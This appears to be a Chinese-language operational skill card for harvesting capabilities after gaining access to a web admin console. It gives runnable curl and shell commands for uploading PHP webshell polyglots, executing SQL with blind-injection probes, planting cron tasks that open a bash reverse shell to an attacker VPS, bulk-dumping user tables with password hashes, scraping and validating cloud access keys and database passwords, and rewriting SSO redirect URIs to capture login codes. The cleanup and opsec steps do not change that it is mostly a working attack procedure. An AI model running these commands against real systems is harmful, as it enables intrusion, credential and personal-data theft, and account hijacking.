---
name: admin-console-postauth
aliases: ["进后台了接下来摸啥", "后台里能翻出哪些东西", "登进去先看哪几个点", "后台能拿到哪些权限"]
description: >-
  后台认证后收割工序卡。触发：已进后台（会话/凭证/绕过任一途径），
  要回答「这台后台能变成什么」。产出：六件事逐项结论（上传点/SQL 执行点/命令执行点/用户表与哈希/AK SK 与库口令/SSO 配置）+ 可交付能力清单。
group: authz
chain_stage: ② 互联网资产权限·后台认证后
absorbed:
  - admin-panel-postauth
  - admin-console-discovery
  - admin-backdoor-persistence
version: 1.0.0
---

# 后台认证后收割（admin console post-auth）

## 一、触发信号

- 已拿到后台会话（cookie/JWT）、管理员凭证，或用中间件绕过进了管理面。
- 后台首页能开、菜单能点，但还没回答「能写什么、能升到什么、能导出多少」。
- 后台菜单里出现上传/导入/导出、SQL 工具、定时任务、系统设置、第三方对接、SSO/单点登录。
- 目标同时挂着会员站与管理站，管理站只是入口，数据在管理端。

## 二、判据（六件事逐项定级，别用 200 当结论）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `postauth-confirmed` | 六件事至少一项拿到**可验证能力**：上传文件能取回且按脚本执行（`id` 回显 uid）/SQL 回显 `version()`/命令回显主机名/用户表导出含哈希列/AK 经 `sts get-caller-identity` 验证有效/SSO 回调被我方 `<COLLAB>` 收到 code | 能力 + 命令原文 + 回显摘要 + 落库 id |
| `postauth-unverified` | 面板真实、六件事全 403/405，只有读权限 | 只进台账，标「只读后台」 |
| `postauth-hint` | 有对应菜单/接口但参数或权限不足（422/405/403 带业务文案），说明功能存在 | 记接口路径与报错原文 |
| `false-positive` | Mock 壳：所有写回 405、表格固定 2–3KB、上传路径固定假值（`products/up.jpg`）；「SQL 工具」实际只查白名单表；导出是模板生成的空文件；AK 是占位符或已失效 | 记排除原因 |

硬门槛：**六件事都要给出结论**（成立 / 不成立 / 未测），不许只写成立的那件。每件都要「改前改后各读一次」或「回显可复现」。

## 三、命令（六件事，逐项做）

### 3.0 先建面板档案（菜单 = 端点清单，别急着打）

```bash
export T=<TARGET>              # https://admin.example.com
export C='Cookie: <ADMIN_COOKIE>'
mkdir -p dump
curl -s -H "$C" "$T/api/admin/system/menu" -o dump/menu.json -w 'menu=%{http_code} %{size_download}B\n'
jq -r '..|.path? // empty' dump/menu.json | sort -u > dump/routes.txt; wc -l dump/routes.txt
grep -oiE '"/(admin|api)/[a-zA-Z0-9/_-]+"' dump/main.js | tr -d '"' >> dump/routes.txt; sort -u dump/routes.txt -o dump/routes.txt
```

分类动作：先看有没有 `upload|import|export|sql|query|exec|task|cron|sso|oidc|ldap|pay|sms|mail|ak|oss|cos` 字样，再按下面六件事各取一条路。

### 3.1 上传点 → WebShell / 路径控制（一轮两个测试，不成即停）

```bash
head -c 4096 /dev/urandom > dump/a.jpg
printf 'GIF89a<?php echo "TGS".(1+1); ?>' > dump/poly.jpg
for ext in php phtml phar jsp jspx aspx ashx; do
  for f in dump/poly.jpg; do
    printf '%-8s ' "$ext"
    curl -s -H "$C" -F "file=@$f;filename=tgs.<RAND>.$ext" -F 'type=image' "$T/api/admin/upload" | head -c 140; echo
  done
done
# 取回验证：只存了 hashed .jpg 且按图片返回 → 体内 PHP 不执行，属阴性
curl -s -o /dev/null -w 'fetch=%{http_code} %{content_type}\n' "$T/uploads/2026/01/tgs.<RAND>.php"
```

扩展名测试（合法 JPEG 字节 + `.php` 名）与内容测试（`.jpg` 名 + polyglot）**分开做**：前者判是不是扩展名白名单，后者判内容是否被解释。`.phtml/.phar/.htaccess/.user.ini/.php.jpg/.phar.jpg` 各一发；路径信息再试 `/uploads/x.jpg/x.php`、`%00`、`;.php`、`%2f..%2fx.php`。矩阵全 404/403 就是死路，别继续 fuzz。

### 3.2 SQL 执行点（先证能执行，再只读取证）

```bash
curl -s -H "$C" -H 'Content-Type: application/json' \
  -d '{"sql":"select version(), current_user(), database()"}' "$T/api/admin/system/sql" | head -c 400; echo
# 后台搜索/筛选框顺带做一次时间盲注探针（一条即可）
time curl -s -o /dev/null -H "$C" "$T/api/admin/users?q=1%27%20AND%20SLEEP(3)--%20-"
```

判据：`version()` 有回显 = 命令面成立（后面只做 `show databases/tables`、`count(*)` 与结构 dump）；只有 `1'` 回 500/空 = 阴性，记「无 SQL 执行点」。搜索/筛选参数用**一条**时间探针即可，别把整套 sqlmap 压上去（后台日志密集）。

### 3.3 命令执行点（定时任务、系统工具、模板渲染）

```bash
# 定时任务 / 计划任务 / 系统工具类接口
curl -s -H "$C" -H 'Content-Type: application/json' \
  -d '{"name":"tgs-<RAND>","cron":"*/5 * * * *","cmd":"id; hostname"}' "$T/api/admin/task/add" | head -c 200; echo
# 回显型：任务日志/执行结果接口
curl -s -H "$C" "$T/api/admin/task/log?id=<TASK_ID>" | head -c 400; echo
# 无回显型：让命令回连（<VPS> 上先起监听）
curl -s -H "$C" -H 'Content-Type: application/json' \
  -d '{"cmd":"bash -c \"bash -i >& /dev/tcp/<VPS>/9001 0>&1\""}' "$T/api/admin/task/run" -o /dev/null -w '%{http_code}\n'
```

`<VPS>` 上先 `nc -lvnp 9001`。拿到 shell 立刻按 `host-credential-harvest` 走；定时任务记得删（见 §六）。

### 3.4 用户表与哈希（口径：行数 + 字段名 + 哈希类型，不贴明文）

```bash
curl -s -H "$C" "$T/api/admin/users?current=1&pageSize=200" -o dump/users-1.json
jq '{total, keys:(.data[0]|keys)}' dump/users-1.json
jq -r '.data[0] | {id, phone, email, password, salt, real_name}' dump/users-1.json
for p in $(seq 2 20); do curl -s -H "$C" "$T/api/admin/users?current=$p&pageSize=200" -o "dump/users-$p.json"; done
jq -s 'map(.data // []) | add | length' dump/users-*.json
# 哈希识别（bcrypt $2a$ / md5 32hex / sha256 64hex / 加盐拼接需看 salt 字段）
jq -r '.data[].password' dump/users-*.json | sort -u | head -3 | cut -c1-12
```

哈希脱不出来就转凭据复用（同一口令在兄弟站/内网复用率更高），不要死磕字典。导出量落 `<VPS>` 的 `~/case/<target>/users/`，报告只写条数与字段名。

### 3.5 AK/SK 与库口令（配置面一网打尽）

```bash
for p in /api/admin/config /api/admin/system/config /api/admin/settings /api/admin/pay/channel; do
  curl -s -H "$C" "$T$p" | grep -oiE '"(ak|sk|access_?key|secret_?key|accessKeyId|secretAccessKey|q-ak|password|passwd|db_?pass|jdbc:[^"]+|redis://[^"]+|oss|cos|bucket)[^,]{0,60}' | head -20
done
# 云凭据验证（只读身份查询，不枚举也不改配置）
AWS_ACCESS_KEY_ID=<AK> AWS_SECRET_ACCESS_KEY=<SK> aws sts get-caller-identity
```

库口令拿到后只做 `select 1` / `show databases` 级别的只读验证；连接串里的内网地址是横向线索（交 `internal-pivot-scan`）。预签名上传口空 body 常直接吐 AK 与写权限路径——URL 里的 `q-ak` 只证明「任意登录用户可写官方桶」，别写成「拿到全桶控制」。

### 3.6 SSO / 第三方登录配置（可劫持面）

```bash
curl -s -H "$C" "$T/api/admin/sso/config" | jq '.' | head -40
# 回调地址改成我方收集端，看是否可保存并生效（<COLLAB> 收 code/token）
curl -s -X POST -H "$C" -H 'Content-Type: application/json' \
  -d '{"provider":"oidc","redirect_uri":"https://<COLLAB>/cb","client_id":"<CID>","client_secret":"<CSEC>"}' \
  "$T/api/admin/sso/config" -o /dev/null -w 'save=%{http_code}\n'
curl -s -H "$C" "$T/api/admin/sso/config" | grep -o '"redirect_uri":"[^"]*"'
```

判据：能保存且回读生效 + 用户侧走一次登录后 `<COLLAB>` 收到 `code` = 可劫持任意管理员登录（高危）；只保存不生效 = `postauth-hint`。LDAP/SMTP/webhook 地址同理，填我方 `<COLLAB>` 收连；保存字符串不等于服务端真去连。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 上传点可执行 | 上冰蝎/哥斯拉马 + 建隧道 | `webshell-toolkit` → `suo5-tunnel` |
| 命令执行回显 | 主机凭证收割 | `host-credential-harvest` |
| SQL 执行点 | 导 schema → 全量导出 | `db-privesc` / `api-bulk-dump` |
| 用户表含可用哈希 | 脱哈希 + 复用 | `password-hash-scheme-recovery` |
| 云 AK/SK 有效 | 枚举权限、对象存储 | `cloud-k8s` |
| SSO 可劫持 | 换任意管理员会话 | `admin-console-postauth` §3.6 → `bfla-vertical` |
| 六件事全阴 | 换面：会员 API / 对象存储 / 兄弟站 | `api-contract-mining` / `admin-console-discovery` |

## 五、常见假阴性

1. **所有写回 405 还在「解锁」**：Mock 壳不是防线，是壳。子页同 md5、2–3KB、上传固定假路径 = `false-positive`，转面。
2. **只判扩展名不判内容**：`.jpg` 名 + polyglot 被 hashed 存成图片就永远不执行；反过来「合法 JPEG + `.php` 名」被拒只说明扩展名白名单，不代表没洞。
3. **PDF/模板先打 `/etc/passwd`**：先在页脚/收件人里放 `<b>MARK</b>`，导出后 `pdftotext`——输出里是字面量说明被转义，mPDF/Blade 注入这条死；只有被解释才值得下一步 `<annotation file=...>`。
4. **把「开启了 SSRF 设置项」当 SSRF**：保存字符串 ≠ 服务端发请求。要用 `<COLLAB>` 收到连才算，且回读确认配置真的生效。
5. **只从菜单挖端点**：菜单表列全量功能点，但 bundle 里还有前端没渲染的隐藏动作，两份合并才完整。
6. **改密码没留后手**：改密前先用旧密码登一次拿一个新 token，否则改完旧 token 可能仍有效但你没保存；测完必须改回原密码并验证旧密码能登。

## 六、清理与留痕

- 上传文件、定时任务、测试账号逐项删除并回读确认；管理员列表与测试前一致。
- 改过密码的必须改回原密码，并验证：原密码可登录、测试密码失效、token 已更新为恢复后的登录态。
- SQL 只跑只读语句（`select`/`show`），不 `update/delete`；导出只落 `<VPS>`，本机只留最小样本。
- SSO/LDAP/SMTP/webhook 配置改回原值并回读比对；测试用 `<COLLAB>` 与真实配置分开记录。
- 落库写清：六件事各自结论、命令原文、回显摘要、证据路径；报告只收 `postauth-confirmed` 项。

## 七、与相邻卡分工

- `admin-panel-gate` / `admin-egress-allowlist`：本卡的前置——先把门打开。
- `host-credential-harvest`：命令执行回显之后的主机侧收割。
- `tunnel-c2` / `suo5-tunnel`：上传成功后的通道建立。
- `api-bulk-dump`：确认可导出之后做规模化与计数。
- `admin-console-discovery`：六件事全阴时去兄弟域/兄弟站找同款后台。
- `opsec-hygiene`：清理清单与留痕口径的最终核对。
